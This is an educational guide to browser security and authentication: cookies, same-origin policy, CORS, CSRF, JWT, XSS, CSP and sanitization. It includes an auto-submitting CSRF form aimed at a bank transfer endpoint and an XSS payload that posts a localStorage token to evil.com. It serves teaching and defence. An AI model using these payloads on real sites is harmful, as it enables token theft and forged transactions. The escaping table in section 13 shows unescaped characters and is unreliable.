# Web Security & Authentication Architecture — Deep Conceptual Guide

## Table of Contents

1. HTTP and the Stateless Web
2. Domains, Origins, and Browser Isolation
3. Cookies — Why They Were Introduced
4. Same-Origin Policy (SOP)
5. CORS (Cross-Origin Resource Sharing)
6. Session-Based Authentication
7. CSRF (Cross-Site Request Forgery)
8. Modern Browser Cookie Protections
9. JWT Authentication
10. localStorage vs Cookies vs Memory
11. XSS (Cross-Site Scripting)
12. CSP (Content Security Policy)
13. Sanitization & Escaping
14. Modern Authentication Architectures
15. Mobile App Authentication
16. Browser Security Evolution Timeline
17. Final Mental Models

---

# 1. HTTP and the Stateless Web

The original web was built on HTTP.

HTTP is a **stateless protocol**.

That means:

```txt
Each request is independent.
The server does not automatically remember previous requests.
```

Example:

```txt
Request 1 -> Open homepage
Server responds

Request 2 -> Open profile page
Server has no idea this is same user
```

This caused major problems:

- users could not stay logged in
- shopping carts would disappear
- personalization was impossible
- websites had no memory of users

This led to the invention of cookies.

---

# 2. Domains, Origins, and Browser Isolation

These concepts are extremely important because browser security heavily depends on them.

---

## What is a Domain?

A domain is the human-readable name of a website.

Examples:

```txt
google.com
amazon.in
openai.com
```

Instead of remembering IP addresses:

```txt
142.250.xxx.xxx
```

humans use domains.

---

## Domain Structure

Example:

```txt
mail.google.com
```

Breakdown:

| Part   | Meaning          |
| ------ | ---------------- |
| com    | Top-level domain |
| google | Main domain      |
| mail   | Subdomain        |

---

## What is an Origin?

An origin is:

```txt
scheme + domain + port
```

Examples:

| URL                                                  | Origin           |
| ---------------------------------------------------- | ---------------- |
| [https://example.com](https://example.com)           | origin A         |
| [http://example.com](http://example.com)             | different origin |
| [https://api.example.com](https://api.example.com)   | different origin |
| [https://example.com:8080](https://example.com:8080) | different origin |

Origins are used heavily in browser security.

---

## Domain vs Origin

| Feature            | Uses Domain   | Uses Origin |
| ------------------ | ------------- | ----------- |
| Cookies            | Mostly domain | No          |
| localStorage       | No            | Yes         |
| sessionStorage     | No            | Yes         |
| DOM access         | No            | Yes         |
| CORS               | No            | Yes         |
| Same-Origin Policy | No            | Yes         |

---

# 3. Cookies — Why They Were Introduced

Cookies solved the problem of stateless HTTP.

Without cookies:

```txt
Every request looked like a new stranger.
```

Cookies allowed browsers to persist identity information.

---

## Basic Flow

### Step 1 — Server Sends Cookie

```http
Set-Cookie: session_id=abc123
```

Browser stores it.

---

### Step 2 — Future Requests

Browser automatically sends:

```http
Cookie: session_id=abc123
```

Now server recognizes user.

---

## Important Browser Behavior

Cookies are:

```txt
browser-managed automatic credentials
```

Browser automatically:

- stores them
- attaches them
- expires them
- applies security rules

---

## Important Rule

Cookies are attached based on:

```txt
request destination domain
```

NOT based on:

```txt
which site initiated the request
```

This distinction created CSRF vulnerabilities.

---

# 4. Same-Origin Policy (SOP)

As the web evolved, browsers needed security isolation.

Without isolation:

```txt
Any website could freely access another website's data.
```

This would destroy security.

---

## SOP Rule

JavaScript from one origin cannot freely access resources/data from another origin.

Example:

```txt
app.com JS
cannot read
bank.com responses
```

---

## What SOP Protects

SOP protects:

- DOM access
- localStorage
- sessionStorage
- reading AJAX/fetch responses
- cookies (indirectly)

---

## Important Clarification

SOP mainly restricts:

```txt
READING cross-origin data
```

It does NOT completely block:

```txt
sending requests
```

This distinction is extremely important.

---

# 5. CORS (Cross-Origin Resource Sharing)

SOP was too restrictive for modern applications.

Modern frontend/backend apps needed:

```txt
frontend.example.com
↓
api.example.com
```

But SOP blocked response access.

---

## What CORS Does

CORS allows servers to explicitly allow certain origins.

Example request:

```http
Origin: https://app.com
```

Server response:

```http
Access-Control-Allow-Origin: https://app.com
```

Browser then allows JS to read response.

---

## Important Clarification

CORS controls:

```txt
whether browser allows JS to READ response
```

CORS does NOT fundamentally control:

```txt
whether request can be sent
```

---

## Important Security Insight

CORS is enforced by:

```txt
the browser
```

not the server.

Server only declares permissions.

---

# 6. Session-Based Authentication

Traditional authentication used:

```txt
server-side sessions + cookies
```

---

## Login Flow

### Step 1 — User Logs In

```http
POST /login
```

---

### Step 2 — Server Creates Session

```txt
session_id -> user mapping
```

stored on server/database/cache.

---

### Step 3 — Cookie Sent

```http
Set-Cookie: session=abc123
```

---

### Step 4 — Browser Automatically Sends Cookie

```http
Cookie: session=abc123
```

Server identifies user.

---

# 7. CSRF (Cross-Site Request Forgery)

CSRF exists because:

```txt
cookies are automatic
```

---

## The Core Problem

Suppose user is logged into:

```txt
bank.com
```

Browser has:

```txt
Cookie: session=abc123
```

---

## Attack Scenario

User visits:

```txt
evil.com
```

evil.com contains:

```html
<form action="https://bank.com/transfer" method="POST">
  <input name="amount" value="100000" />
</form>

<script>
  document.forms[0].submit()
</script>
```

---

## What Browser Does

Browser sees:

```txt
Request is going TO bank.com
```

Browser attaches bank.com cookies automatically.

---

## Important Insight

Browser historically checked:

```txt
Where is request GOING?
```

NOT:

```txt
Who initiated request?
```

This enabled CSRF.

---

## Why CORS Does NOT Stop CSRF

CORS mainly protects:

```txt
READING responses
```

CSRF abuses:

```txt
sending authenticated requests
```

Different problem.

---

## CSRF Tokens

Modern servers require:

- valid cookie
- valid CSRF token

Example:

```http
X-CSRF-Token: random123
```

Attacker site cannot read legitimate token because same-origin protections block it.

---

# 8. Modern Browser Cookie Protections

Modern browsers introduced stronger cookie protections.

---

## HttpOnly

```http
Set-Cookie: session=abc123; HttpOnly
```

Prevents JavaScript from reading cookie.

Protects against:

```txt
XSS token theft
```

---

## Secure

```http
Set-Cookie: session=abc123; Secure
```

Cookie only sent over HTTPS.

Protects against:

```txt
network interception
```

---

## SameSite

```http
Set-Cookie: session=abc123; SameSite=Lax
```

Restricts cross-site cookie attachment.

Helps mitigate:

```txt
CSRF
```

---

## SameSite Modes

| Mode   | Behavior                     |
| ------ | ---------------------------- |
| Strict | Only same-site requests      |
| Lax    | Allows some navigation flows |
| None   | Allow cross-site usage       |

---

# 9. JWT Authentication

JWT = JSON Web Token.

JWT is:

```txt
portable signed identity data
```

---

## Traditional Session Auth

```txt
session_id -> DB lookup
```

---

## JWT Auth

Server returns:

```json
{
  "token": "eyJhbGciOiJIUzI1Ni..."
}
```

Frontend sends:

```http
Authorization: Bearer JWT
```

---

## Important Insight

JWT is:

```txt
authentication format
```

Cookies/headers are:

```txt
transport mechanisms
```

These are separate concepts.

---

## Why Industry Liked JWT

JWT enabled:

- stateless auth
- microservices
- distributed systems
- mobile apps
- third-party APIs

Server verifies signature directly instead of session DB lookup.

---

# 10. localStorage vs Cookies vs Memory

---

## localStorage

### Advantages

- simple
- persistent
- manual control

### Risks

JavaScript can read it.

Vulnerable to:

```txt
XSS
```

---

## Cookies

### Advantages

- automatic transport
- HttpOnly support
- Secure support
- SameSite support

### Risks

Historically vulnerable to:

```txt
CSRF
```

---

## Memory Storage

Tokens only kept in JS memory.

### Advantages

- disappears on refresh
- harder persistence attacks

### Disadvantages

- user loses auth on refresh

---

# 11. XSS (Cross-Site Scripting)

XSS means:

```txt
attacker injects JS into trusted origin
```

This is extremely severe.

---

## Why XSS Is Dangerous

Once attacker JS executes inside:

```txt
bank.com
```

browser treats it as trusted same-origin code.

Attacker may gain:

- localStorage access
- DOM access
- authenticated API access
- user data access

---

## Example Vulnerability

Dangerous code:

```javascript
element.innerHTML = userInput
```

Attacker input:

```html
<script>
  fetch("https://evil.com", {
    method: "POST",
    body: localStorage.getItem("token"),
  })
</script>
```

Now attacker steals token.

---

## Important Clarification

Other websites cannot directly access another site's localStorage.

The danger is:

```txt
attacker code executing INSIDE trusted origin
```

---

# 12. CSP (Content Security Policy)

CSP is a browser security policy.

Server sends header like:

```http
Content-Security-Policy:
script-src 'self'
```

---

## What CSP Does

CSP tells browser:

```txt
which scripts/resources are allowed
```

---

## CSP Can Restrict

- inline scripts
- unknown script URLs
- eval()
- injected third-party JS
- dangerous dynamic execution

---

## Example

Without CSP:

```html
<script>
  alert(1)
</script>
```

executes.

With strict CSP:

browser blocks it.

---

## Important Insight

CSP is:

```txt
defense-in-depth
```

It reduces XSS impact.

It does NOT magically solve all XSS.

---

# 13. Sanitization & Escaping

---

## Escaping HTML

Convert dangerous characters into safe text.

Example:

| Character | Escaped |
| --------- | ------- |
| <         | <       |
| >         | >       |

---

## Sanitization

Remove dangerous HTML/JS entirely.

Example:

```html
<script>
  alert(1)
</script>
```

becomes safe text or removed.

---

## Dangerous APIs

Avoid:

```javascript
innerHTML
```

Prefer:

```javascript
textContent
```

---

## React Safety

Safe:

```jsx
<div>{userInput}</div>
```

React escapes automatically.

Dangerous:

```jsx
<div dangerouslySetInnerHTML={{ __html: userInput }} />
```

---

# 14. Modern Authentication Architectures

Modern systems often combine multiple ideas.

---

## Traditional Architecture

```txt
Browser
↓
Server-rendered app
↓
Session cookie auth
```

---

## Modern SPA Architecture

```txt
React/Vue/Angular frontend
↓
API server
↓
JWT auth
```

---

## Modern Secure Browser Setup

Very common today:

```txt
JWT inside HttpOnly Secure SameSite cookie
```

Benefits:

- JWT scalability
- HttpOnly protection
- SameSite protection
- browser-managed persistence

---

## Important Insight

JWT and Cookies are NOT competitors.

JWT = identity format

Cookie/Header = transport mechanism

---

# 15. Mobile App Authentication

Mobile apps do not rely on browser cookie engines.

They manually manage tokens.

---

## Mobile Flow

### Login

Server returns:

```json
{
  "access_token": "JWT123"
}
```

---

## App Stores Token Securely

Examples:

| Platform | Secure Storage |
| -------- | -------------- |
| Android  | Keystore       |
| iPhone   | Keychain       |

---

## Future Requests

App manually sends:

```http
Authorization: Bearer JWT123
```

---

## Important Security Difference

Browser main threat:

```txt
malicious JS/XSS
```

Mobile main threats:

- rooted devices
- malware
- runtime attacks
- reverse engineering

---

# 16. Browser Security Evolution Timeline

---

## Step 1

HTTP was stateless.

Solution:

```txt
Cookies
```

---

## Step 2

Automatic cookies introduced CSRF.

Solution:

```txt
CSRF protection
SameSite
```

---

## Step 3

Websites needed isolation.

Solution:

```txt
Same-Origin Policy
```

---

## Step 4

SOP became too restrictive.

Solution:

```txt
CORS
```

---

## Step 5

Rich JS apps increased injection risk.

Problem:

```txt
XSS
```

Solutions:

- CSP
- sanitization
- escaping
- HttpOnly

---

## Step 6

SPAs/mobile apps/microservices emerged.

Solution:

```txt
JWT + API-based auth
```

---

# 17. Final Mental Models

---

## SOP

```txt
Default browser isolation model
```

---

## CORS

```txt
Controlled cross-origin reading permissions
```

---

## Cookies

```txt
Automatic browser-managed identity transport
```

---

## CSRF

```txt
Abuse of automatic cookie attachment
```

---

## SameSite

```txt
Restrict cross-site cookie sending
```

---

## JWT

```txt
Portable signed identity format
```

---

## localStorage JWT

```txt
Manual auth transport but vulnerable to XSS theft
```

---

## HttpOnly Cookies

```txt
Prevent JavaScript access to auth token
```

---

## XSS

```txt
Attacker JS executes inside trusted origin
```

---

## CSP / Sanitization / Escaping

```txt
Prevent attacker-controlled JS execution
```

---

# Final Core Insight

The history of the web is largely:

```txt
new capability
→ new attack surface
→ new defense mechanism
```

Understanding these concepts together is the correct way to understand modern web architecture and browser security.
